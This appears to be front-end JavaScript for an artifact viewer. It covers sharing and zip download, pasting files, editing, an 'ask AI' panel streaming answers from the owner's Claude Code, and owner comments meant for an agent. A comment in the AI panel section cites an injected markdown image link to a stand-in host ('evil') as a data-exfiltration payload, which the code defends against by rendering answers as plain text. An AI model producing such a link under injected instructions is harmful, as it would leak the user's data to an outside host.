  e.target.disabled = true;
  const r = await fetch("/api/share", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ on }) }).catch(() => null);
  e.target.disabled = false;
  // A 500 turning it off: off, but not saved (the server's text says what that means), so not "couldn't"
  if (!r?.ok) impSay(r?.status === 500 && !on ? (await r.text()).trim() : t("切り替えられませんでした：") + (r ? (await r.text()).trim() : t("接続できません")));
  refreshShares();
});
// Share: send or save the version's files, or make a public link. What it's for is fixed when the menu opens.
// iPhone (touch, can share files): the share sheet. iOS opens it only right after a tap, so the files are
// fetched when the menu opens and the tap on "send" shares them. Elsewhere: a plain download.
const SEND_MAX = 100 << 20; // an iPhone holds them in memory; bigger opens in Safari instead
const safeName = s => s.replace(/[\x00-\x1f\x7f/\\:*?"<>|]+/g, "-").trim().slice(0, 80) || "artifact";
const MB = n => n < 1048576 ? Math.max(1, Math.round(n / 1024)) + " KB" : (n / 1048576).toFixed(n < 10485760 ? 1 : 0) + " MB";
let job = null;
const sendSay = t => $("#shm-send-t").textContent = t;
$("#share").addEventListener("click", () => {
  const a = cur;
  if (!a) return;
  const v = a.versions.length > 1 ? +$("#ver").value || a.version : a.version;
  const ver = a.versions.find(x => x.version === v);
  if (!ver) return;
  job?.ctl.abort();
  // A page with its pictures, or anything in folders, goes as one zip; otherwise the files as they are to the share
  // sheet (photos can be saved to Photos), in the viewer's order. Opened in Safari or saved, several files are
  // always one zip (many).
  const zip = ver.files.length > 1 && /\.(html?|md|markdown)$/i.test(ver.entry) || ver.files.some(f => f.includes("/"));
  job = { id: a.id, v, title: a.title, entry: ver.entry, files: ver.files.slice().sort(byName), zip, many: zip || ver.files.length > 1, ctl: new AbortController(),
    sheet: matchMedia("(pointer: coarse)").matches && !!navigator.canShare?.({ files: [new File([""], "a.txt", { type: "text/plain" })] }) };
  shareFor = { id: a.id, v, title: a.title, entry: ver.entry, files: ver.files };
  $("#shm-what").textContent = t("「{0}」", a.title) + " v" + v;
  $("#shm-err").textContent = "";
  $("#shm-send").disabled = false;
  $("#shm-link").hidden = !aiSt?.owner;
  sendSay(zip ? t("フォルダごと zip 1 つで") : ver.files.length > 1 ? t("{0} 個のファイルを zip 1 つで", ver.files.length) : ver.files[0]);
  $("#shm").showModal();
  $("#shm").focus();
  if (job.sheet) prepareSend(job);
});
const zipURL = s => `/api/artifacts/${s.id}/versions/${s.v}/zip`;
async function prepareSend(s) {
  const b = $("#shm-send"), signal = s.ctl.signal;
  b.disabled = true;
  sendSay(t("用意しています…"));
  try {
    // Sizes first, so a long video isn't pulled into memory
    let total = 0;
    for (const f of s.files) total += +(await fetch(fileURL(s.id, s.v, f), { method: "HEAD", signal })).headers.get("Content-Length") || 0;
    if (total > SEND_MAX) {
      s.open = true;
      sendSay(t(s.many ? "大きいので（{0}）zip 1 つにして Safari でダウンロードします" : "大きいので（{0}）Safari で開きます。そこの共有ボタンから送ってください", MB(total)));
    } else {
      const got = [];
      for (const f of s.zip ? [null] : s.files) {
        const r = await fetch(f ? fileURL(s.id, s.v, f) : zipURL(s), { signal });
        if (!r.ok) throw new Error(`${r.status} ${(await r.text()).trim()}`);
        const blob = await r.blob();
        got.push(new File([blob], f ? f.split("/").pop() : safeName(s.title) + ".zip", { type: blob.type || "application/octet-stream" }));
      }
      if (navigator.canShare({ files: got })) {
        s.ready = got;
        sendSay(t("タップで送る（{0} 個・{1}）", got.length, MB(got.reduce((n, f) => n + f.size, 0))));
      } else {
        s.open = true;
        sendSay(t(s.many ? "この種類は共有シートで送れないので、zip 1 つにして Safari でダウンロードします" : "この種類は共有シートで送れないので、Safari で開きます"));
      }
    }
  } catch (e) {
    if (e.name === "AbortError") return;
    $("#shm-err").textContent = t("用意できませんでした：") + e.message;
    sendSay("");
    return;
  }
  if (job === s) b.disabled = false;
}
// Downloads are plain links to the server (never a blob: URL, which would run as this page's origin)
const fetchLink = (href, download) => { const l = el("a", { href }); if (download) l.download = download; else { l.target = "_blank"; l.rel = "noopener"; } document.body.append(l); l.click(); l.remove(); };
$("#shm-send").addEventListener("click", () => {
  const s = job;
  if (!s || $("#shm-send").disabled) return;
  if (s.ready) return navigator.share({ files: s.ready }).then(() => $("#shm").close(), e => { if (e.name !== "AbortError") $("#shm-err").textContent = t("送れませんでした：") + e.message; });
  if (s.open) return fetchLink(s.many ? zipURL(s) : fileURL(s.id, s.v, s.entry));
  // Mac and others: download (Safari keeps only the last of several at once). The files origin answers ?download
  // with "attachment"; the name is the file's
  if (s.many) fetchLink(zipURL(s), safeName(s.title) + ".zip");
  else fetchLink(fileURL(s.id, s.v, s.entry) + "?download", s.entry.split("/").pop());
  $("#shm").close();
});
$("#shm").addEventListener("close", () => job?.ctl.abort());
$("#shm-no").addEventListener("click", () => $("#shm").close());
$("#shm-link").addEventListener("click", () => {
  $("#shm").close();
  $("#sh-what").textContent = t("「{0}」", shareFor.title) + " v" + shareFor.v;
  // What a link opens: what its page shows, as the server decides (shareShows in share_public.go)
  const { entry, files } = shareFor, page = ["HTML", "Markdown"].includes(kind(entry));
  const reach = page ? files : kind(entry) === "画像" ? files.filter(f => kind(f) === "画像") : [entry];
  $("#sh-js").hidden = !reach.some(f => /\.(x?html?|xht|svg|xml)$/i.test(f)); // only pages that can run script
  $("#sh-reach").textContent = reach.length === 1 ? t("リンクから開けるのは {0} だけです。", entry)
    : t(page ? "リンクからは、この版のファイル {0} 個すべてが開けます（ページがほかのファイルを読み込むことがあるため）。"
      : "リンクから開けるのは、この版の画像 {0} 枚です。", reach.length);
  $("#sh-err").textContent = "";
  $("#sh-note").value = "";
  $("#sh-list").replaceChildren();
  $("#sh").showModal();
  $("#sh").focus(); // the dialog, not the note field (on iPhone that would open the keyboard)
  refreshShares();
});
$("#sh-make").addEventListener("click", async () => {
  const b = $("#sh-make");
  if (b.disabled || !shareFor) return;
  b.disabled = true;
  const r = await fetch(`/api/artifacts/${shareFor.id}/shares`, { method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ version: shareFor.v, days: +$("#sh-days").value, note: $("#sh-note").value }) }).catch(() => null);
  b.disabled = false;
  if (r?.ok) $("#sh-note").value = "";
  $("#sh-err").textContent = r?.ok ? "" : t("作れませんでした：") + (r ? (await r.text()).trim() : t("接続できません"));
  refreshShares();
});
$("#sh-set").addEventListener("click", () => { $("#sh").close(); $("#gear").click(); });
$("#sh-no").addEventListener("click", () => $("#sh").close());
// ==== Add: paste text, pick or drop files ====
$("#addm-paste").addEventListener("click", () => {
  $("#addm").close();
  $("#pa-text").value = "";
  $("#pa-kind").value = "html";
  $("#pa-err").textContent = "";
  $("#pa").showModal();
  $("#pa-text").focus();
});
$("#pa-no").addEventListener("click", () => $("#pa").close());
// A copied code block may keep its ``` fence; the page is what is inside
const unfence = t => t.trim().match(/^```[\w-]*\n([\s\S]*?)\n```$/)?.[1] ?? t.trim();
const kindOf = t => /^(<\?xml[^>]*>\s*)?(<!--[\s\S]*?-->\s*)*<svg[\s>]/i.test(t) ? "svg" : /<!doctype html|<html[\s>]|<body[\s>]|<\/(div|p|script|style)>/i.test(t) ? "html" : "md";
$("#pa-text").addEventListener("input", () => { $("#pa-kind").value = kindOf(unfence($("#pa-text").value)); });
$("#pa-go").addEventListener("click", () => {
  const text = unfence($("#pa-text").value), k = $("#pa-kind").value;
  if (!text) return void ($("#pa-err").textContent = t("何も貼り付けられていません"));
  // Title: the page's <title>, or the first heading of the notes; else the dialog's default from the name
  const title = (k === "html" ? new DOMParser().parseFromString(text, "text/html").title : k === "md" ? text.match(/^#\s+(.+)$/m)?.[1] : new DOMParser().parseFromString(text, "image/svg+xml").querySelector("title")?.textContent)?.trim() || "";
  const [name, type] = { html: ["index.html", "text/html"], svg: ["image.svg", "image/svg+xml"], md: ["note.md", "text/markdown"] }[k];
  $("#pa").close();
  ask([{ file: new File([text], name, { type }), name }], title, addFor);
});
// ファイルを選ぶ is its file input (a label), tapped directly: on the iPhone a script's click() on a hidden input
// opened nothing. The menu closes once files come back.
$("#pick").addEventListener("change", () => {
  const i = $("#pick");
  $("#addm").close();
  const list = [...i.files].map(f => ({ file: f, name: f.name }));
  i.value = ""; // the same file can be picked again
  ask(list, "", addFor);
});
// The overlay shows only for files, and counts enters/leaves so moving over children doesn't make it flicker.
// ponytail: a drag that first enters over the viewer's iframe isn't seen (the iframe gets it); entering over the list works
let drags = 0;
const hasFiles = e => e.dataTransfer?.types.includes("Files");
addEventListener("dragenter", e => { if (!hasFiles(e)) return; e.preventDefault(); if (drags++ === 0) $("#drop").hidden = false; });
addEventListener("dragleave", e => { if (hasFiles(e) && --drags <= 0) { drags = 0; $("#drop").hidden = true; } });
addEventListener("dragover", e => { if (hasFiles(e)) e.preventDefault(); });
addEventListener("drop", async e => {
  if (!hasFiles(e)) return;
  e.preventDefault(); // else the browser opens the file in place of the app
  drags = 0;
  $("#drop").hidden = true;
  if ($("dialog[open]:modal")) return;
  const { list, title } = await dropped(e.dataTransfer);
  ask(list, title);
});

// ==== Edit ====
// Edit title, tags and description: no new version. The artifact is fixed when the dialog opens,
// and so is what it showed: only the fields changed here are sent (an agent may change the others meanwhile).
let edId = null, edWas = null;
const edNow = () => ({ title: $("#ed-title").value, description: $("#ed-desc").value, tags: [...edTags.get()], project: $("#ed-proj").value });
$("#edit").addEventListener("click", () => {
  if (!cur) return;
  edId = cur.id;
  $("#ed-title").value = cur.title;
  edTags.set(cur.tags || []);
  $("#ed-desc").value = cur.description || "";
  edProj(cur.project || "");
  edWas = edNow();
  $("#ed-err").textContent = "";
  $("#ed-go").disabled = false;
  $("#ed").showModal();
});
async function save() {
  if ($("#ed-go").disabled || !edId) return;
  const body = Object.fromEntries(Object.entries(edNow()).filter(([k, v]) => JSON.stringify(v) !== JSON.stringify(edWas[k])));
  if (!Object.keys(body).length) return $("#ed").close();
  $("#ed-go").disabled = true;
  const r = await fetch("/api/artifacts/" + edId, { method: "PATCH", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) }).catch(() => null);
  if (!r?.ok) {
    $("#ed-err").textContent = r ? t("保存できませんでした：") + ((await r.text()).trim() || r.status) : t("送れませんでした。Tailscale の接続を確認してください。");
    $("#ed-go").disabled = false;
    return;
  }
  const m = (await r.json()).artifact;
  $("#ed").close();
  put(m); // the new title and tags, without reloading the viewer
  follow(m);
  load();
}
$("#ed-go").addEventListener("click", save);
$("#ed-no").addEventListener("click", () => $("#ed").close());
for (const i of ["#ed-title", "#ed-proj"]) $(i).addEventListener("keydown", e => { if (enter(e)) { e.preventDefault(); save(); } });
$("#ed").addEventListener("close", () => { edId = null; });
// ==== AI に聞く ====
// AI に聞く: the owner's Claude Code on the Mac answers about the version shown, streamed as NDJSON.
// The answer is put in as text only: no Markdown, links or images, so it can't load anything (an injected
// "![](https://evil/?data)" stays text).
async function aiStatus() {
  try { const r = await fetch("/api/ask"); aiSt = r.ok ? await r.json() : false; } catch { aiSt = false; }
  aiSettings(); show();
}
function aiSettings() {
  const st = aiSt || {};
  $("#set-ask").checked = !!st.on;
  $("#set-ask").disabled = !st.owner || !st.available;
  $("#set-share").disabled = !st.owner;
  $("#set-ask-st").textContent = !aiSt ? "" : !st.owner ? t("この ArtiTail の持ち主だけが使えます。")
    : !st.available ? t("この Mac に claude が見つかりません（artitail の -claude で場所を指定できます）。")
    : t("答えるのは {0}（あなたの Claude のサブスクリプション）。道具は使わせず、成果物の中の指示には従わせません。質問と、見ている版の中身（ファイル、動画なら見ている場面）は、Claude Code を通して Anthropic に送られます。", st.claude);
}
$("#set-ask").addEventListener("change", async e => {
  e.target.disabled = true;
  const r = await fetch("/api/ask", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ on: e.target.checked }) }).catch(() => null);
  if (r?.ok) aiSt = await r.json();
  aiSettings(); show();
  if (!r?.ok) $("#set-ask-st").textContent = r ? t("切り替えられませんでした：") + ((await r.text()).trim() || r.status) : t("送れませんでした。Tailscale の接続を確認してください。");
});
// The moment of the video shown (for a question about it): never the very end, which has no frame to show.
// Typing holds it: focusing the field pauses the video.
const videoAt = () => { const v = $("#body video"); return v && v.readyState >= 1 && isFinite(v.duration) ? Math.max(0, Math.min(v.currentTime, v.duration - 0.25)) : null; };
const mmss = t => { t = Math.floor(t); const h = Math.floor(t / 3600), m = Math.floor(t / 60) % 60, s = String(t % 60).padStart(2, "0"); return h ? `${h}:${String(m).padStart(2, "0")}:${s}` : `${m}:${s}`; };
function aiPlace() {
  const at = videoAt();
  $("#ai-q").placeholder = at === null ? t("この成果物について質問") : t("{0} の場面について質問", mmss(at));
  $("#cm-q").placeholder = at === null ? t("この版へのコメント") : t("{0} へのコメント", mmss(at));
}
for (const ev of ["timeupdate", "seeked", "loadedmetadata", "emptied"]) $("#body").addEventListener(ev, aiPlace, true); // they don't bubble
for (const q of ["#ai-q", "#cm-q"]) $(q).addEventListener("focus", () => { $("#body video")?.pause(); aiPlace(); });
// Unsent text belongs to the artifact it was typed on: kept for it, never sent about another one. A new version
// keeps it (a comment is for the next version anyway).
const drafts = new Map();
const idOf = key => key.split("/")[0];
function aiReset(key) {
  aiCtl?.abort();
  // Same artifact: the fields are left alone (setting them moves the caret and ends a Japanese conversion)
  if (idOf(key) !== idOf(aiFor)) for (const q of ["#ai-q", "#cm-q"]) {
    if ($(q).value) drafts.set(idOf(aiFor) + q, $(q).value); else drafts.delete(idOf(aiFor) + q);
    $(q).value = drafts.get(idOf(key) + q) || "";
  }
  // Comments are the artifact's: what the panel said about them stays when only the version changes (a deleted one)
  if (!($("#ai").dataset.mode === "cm" && idOf(key) === idOf(aiFor))) $("#ai-st").textContent = "";
  aiCtl = null; aiFor = key; aiHist = [];
  $("#ai-log").replaceChildren();
  $("#ai-go").textContent = t("送る");
}
// A newer version came while following the latest (#id, a refresh): the talk stays, and says from where on it is
// about that one. Its questions go without the turns about the last one; an answer under way finishes (and isn't one).
function aiNewer(key) {
  const log = $("#ai-log");
  const last = log.lastElementChild, was = last?.dataset.was; // nothing said since the last notice: that one, updated
  if (was || last) {
    const p = el("p", { className: "sys", textContent: t("新しい版 v{0} が届きました。ここまでの会話は v{1} についてです", key.split("/")[1], was || aiFor.split("/")[1]) });
    p.dataset.was = was || aiFor.split("/")[1];
    if (was) last.replaceWith(p); else log.append(p);
    log.scrollTop = log.scrollHeight;
  }
  aiFor = key; aiHist = [];
}
// For the styles: where the viewer's header ends (the panel stays below it) and how tall the panel is (a video ends above it)
const panelVars = () => {
  const s = document.documentElement.style;
  s.setProperty("--vhb", $("#vh").getBoundingClientRect().bottom + "px");
  s.setProperty("--aih", $("#ai").offsetHeight + "px");
};
const panelRO = new ResizeObserver(panelVars);
panelRO.observe($("#vh"));
panelRO.observe($("#ai"));
addEventListener("resize", panelVars);
// Fold to the title bar and back; the answer keeps coming meanwhile
function aiFold(min) {
  $("#ai").classList.toggle("min", min);
  $("#ai-min").setAttribute("aria-expanded", String(!min));
  $("#ai-min").setAttribute("aria-label", t(min ? "ひらく" : "たたむ"));
  if (!min) { $("#ai-st").textContent = aiCtl ? t("答えています…") : ""; $("#ai-log").scrollTop = $("#ai-log").scrollHeight; }
}
// One panel, two uses: asking (ask) and comments (cm). Switching keeps an answer coming.
function openPanel(mode) {
  if ($("#ai").open && $("#ai").dataset.mode === mode && !$("#ai").classList.contains("min")) return aiFold(true);
  $("#ai").dataset.mode = mode;
  $("#ai-t").textContent = t(mode === "cm" ? "コメント" : "AI に聞く");
  if (mode === "cm") renderCm();
  aiFold(false);
  if (!$("#ai").open) $("#ai").show();
  aiPlace();
  if (!matchMedia("(pointer: coarse)").matches) $(mode === "cm" ? "#cm-q" : "#ai-q").focus(); // no keyboard popping up on a phone
}
$("#ask").addEventListener("click", () => openPanel("ask"));
$("#cmt").addEventListener("click", () => openPanel("cm"));
$("#ai-min").addEventListener("click", () => aiFold(!$("#ai").classList.contains("min")));
$("#ai-h").addEventListener("click", () => aiFold(!$("#ai").classList.contains("min")));
$("#ai-x").addEventListener("click", () => $("#ai").close());
$("#ai").addEventListener("keydown", e => { if (e.key === "Escape" && !e.isComposing) $("#ai").close(); }); // not modal: no Esc by itself
$("#ai").addEventListener("close", () => aiCtl?.abort()); // closing stops the answer (and the claude behind it)
async function aiAsk() {
  if (aiCtl) return aiCtl.abort(); // the button says 止める while answering
  const q = $("#ai-q").value.trim(), key = aiFor, at = videoAt();
  if (!q || !key) return;
  const [id, v] = key.split("/");
  const ans = el("p", { className: "a" });
  $("#ai-log").append(el("p", { className: "q" }, ...(at === null ? [] : [el("span", { className: "at", textContent: mmss(at) })]), q), ans);
  $("#ai-q").value = "";
  const log = $("#ai-log"), down = () => { log.scrollTop = log.scrollHeight; };
  down();
  // The server takes 10 earlier turns, 40 KB (and a 64 KB body): keep under both, counting them as sent
  const hist = aiHist.slice(-10), bytes = h => new TextEncoder().encode(JSON.stringify(h)).length;
  while (hist.length && bytes(hist) > 40000) hist.shift();
  const ctl = aiCtl = new AbortController();
  $("#ai-go").textContent = t("止める");
  $("#ai-st").textContent = t("答えています…");
  let text = "", err = "", finished = false;
  try {
    const r = await fetch(`/api/artifacts/${encodeURIComponent(id)}/versions/${v}/ask`, { method: "POST", signal: ctl.signal,
      headers: { "Content-Type": "application/json" }, body: JSON.stringify({ question: q, history: hist, ...(at === null ? {} : { at }) }) });
    if (!r.ok) err = (await r.text()).trim() || t("エラー {0}", r.status);
    else {
      const rd = r.body.pipeThrough(new TextDecoderStream()).getReader();
      for (let buf = ""; ;) {
        const { value, done } = await rd.read();
        if (done) break;
        buf += value;
        for (let i; (i = buf.indexOf("\n")) >= 0; buf = buf.slice(i + 1)) {
          const ev = JSON.parse(buf.slice(0, i));
          if (ev.t) { const at = log.scrollTop + log.clientHeight > log.scrollHeight - 40; text += ev.t; ans.textContent = text; if (at) down(); }
          if (ev.error) err = ev.error;
          if (ev.done) finished = true;
        }
      }
    }
  } catch (e) {
    err = t(e.name === "AbortError" ? "止めました" : "送れませんでした。Tailscale の接続を確認してください。");
  }
  if (!err && !finished) err = t("途中で切れました");
  if (!err && !text) err = t("答えがありませんでした");
  if (aiCtl === ctl) {
    aiCtl = null;
    $("#ai-go").textContent = t("送る");
    $("#ai-st").textContent = $("#ai").classList.contains("min") ? t(err ? "答えられませんでした" : "答えました") : "";
    if (err && !text && !$("#ai-q").value) $("#ai-q").value = q; // nothing came: no retyping
  }
  if (err) ans.append(el("span", { className: "err", textContent: err }));
  else if (aiFor === key) aiHist.push({ q: at === null ? q : t("（{0} の場面）", mmss(at)) + q, a: text });
  down();
}
$("#ai-go").addEventListener("click", aiAsk);
$("#ai-q").addEventListener("keydown", e => { if (enter(e) && !e.shiftKey) { e.preventDefault(); if (!aiCtl) aiAsk(); } }); // Enter never stops it
// ==== Comments: what the owner wants in the next version (their agent reads the open ones over MCP) ====
function renderCm() {
  const a = cur;
  if (!a) return;
  const live = new Set(a.versions.map(v => v.version));
  const cs = (a.comments || []).slice().sort((x, y) => (!!x.done_in - !!y.done_in) || y.created.localeCompare(x.created));
  $("#cm-log").replaceChildren(...(cs.length ? cs.map(c => el("div", { className: "cmt" + (c.done_in ? " done" : "") },
    el("div", { className: "cm-h" },
      el("span", { className: "pill", textContent: `v${c.version}` + (live.has(c.version) ? "" : t("（削除した版）")) }),
      // its moment: a link to it, or plain text once its version is gone (nothing to open)
      ...(c.at == null ? [] : [live.has(c.version) ? el("button", { type: "button", className: "pill at", textContent: mmss(c.at), title: t("この場面を見る"), onclick: () => seekTo(a.id, c.version, c.at) })
        : el("span", { className: "pill", textContent: mmss(c.at) })]),
      ...(c.done_in ? [el("span", { className: "pill ok", textContent: t("v{0} で対応", c.done_in) })] : []),
      el("span", { className: "when", textContent: ago(c.created) })),
    el("p", { className: "cm-t", textContent: c.text }),
    el("div", { className: "cm-a" },
      el("button", { type: "button", disabled: cmBusy.has(c.id), textContent: t(c.done_in ? "未対応に戻す" : "対応済みにする"), onclick: () => cmAct(c, "PATCH", { done: !c.done_in }) }),
      el("button", { type: "button", className: "danger", disabled: cmBusy.has(c.id), textContent: t("削除"), onclick: () => cmAct(c, "DELETE") }))))
    : [el("p", { className: "cm-empty", textContent: t("まだありません。見ていて気づいたことを書いておき、エージェントに頼むと、次の版で直してもらえます。") })]));
}
// A comment's buttons are off while its request runs: a double tap would send two (the second finding it gone).
// A set, not the buttons: every show() draws them anew, and the old ones still take a tap.
const cmBusy = new Set();
function cmAct(c, method, body) {
  if (cmBusy.has(c.id) || method === "DELETE" && !confirm(t("このコメントを削除しますか？ 元に戻せません。"))) return;
  cmBusy.add(c.id);
  renderCm();
  cmSend(method, "/" + c.id, body).finally(() => { cmBusy.delete(c.id); renderCm(); });
}
// The version and moment a comment is about: open that version, then jump once its video is ready.
function seekTo(id, v, at) {
  const go = () => { const vid = $("#body video"); if (!vid) return; const s = () => { vid.currentTime = at; }; vid.readyState >= 1 ? s() : vid.addEventListener("loadedmetadata", s, { once: true }); };
  const { id: hid, v: hv } = parseHash();
  if (hid === id && (hv || cur?.version) === v) return go();
  location.hash = `${id}/v${v}`;
  setTimeout(go, 0); // show() runs on hashchange, before this
}
async function cmSend(method, path, body) {
  const id = cur?.id;
  if (!id) return false;
  let r = null, a = null, why = "";
  try {
    r = await fetch(`/api/artifacts/${encodeURIComponent(id)}/comments${path}`, { method, headers: { "Content-Type": "application/json" }, ...(body ? { body: JSON.stringify(body) } : {}) });
    if (r.ok) a = (await r.json()).artifact;
    // Deleted meanwhile (elsewhere, or by an agent): the reload below shows what is left
    else if (r.status === 404) why = t(path ? "このコメントはもうありません" : "この版はもうありません");
    else why = (await r.text()).trim() || t("エラー {0}", r.status);
  } catch {
    // Cut off after the server answered OK: it may have done it, so the reload below shows what is there
    why = t(r?.ok ? "返事が途中で切れました。表示を更新したので、届いたか確かめてください" : "送れませんでした");
  }
  // The answer is about this artifact: the panel shows it only if that is still the one open (put → show)
  if (cur?.id === id) $("#ai-st").textContent = why;
  if (a) put(a);
  if (a || r?.ok || r?.status === 404) load();
  return !!a;
}
async function cmAdd() {
  const text = $("#cm-q").value.trim(), key = aiFor, v = +key.split("/")[1], at = videoAt();
  if (!text || !v || $("#cm-go").disabled) return;
  $("#cm-go").disabled = true;
  try {
    if (await cmSend("POST", "", { version: v, text, ...(at === null ? {} : { at }) })) {
      if (idOf(aiFor) === idOf(key)) $("#cm-q").value = ""; else drafts.delete(idOf(key) + "#cm-q"); // sent: not kept as a draft
    }
  } finally { $("#cm-go").disabled = false; }
}
$("#cm-go").addEventListener("click", cmAdd);
$("#cm-q").addEventListener("keydown", e => { if (enter(e) && !e.shiftKey) { e.preventDefault(); cmAdd(); } });
// What to tell the agent: only the id (nothing the publisher wrote); it reads the comments itself.
// On a phone it goes to the share sheet (to the agent's app), elsewhere to the clipboard: the button says which
const cmSheet = matchMedia("(pointer: coarse)").matches && !!navigator.share;
$("#cm-copy").textContent = t(cmSheet ? "エージェントに頼む文を送る" : "エージェントに頼む文をコピー");
$("#cm-copy").addEventListener("click", async () => {
  const text = t("ArtiTail の成果物 {0} の未対応のコメントを get_artifact で読み、反映した次の版を publish_artifact で出してください（id を付け、resolves に対応したコメントの id を入れる）。", cur?.id);
  try {
    if (cmSheet) await navigator.share({ text });
    else { await navigator.clipboard.writeText(text); $("#ai-st").textContent = t("コピーしました"); }
  } catch (e) { if (e.name !== "AbortError") $("#ai-st").textContent = t("コピーできませんでした"); }
});

// ==== Start ====
load();
aiStatus();
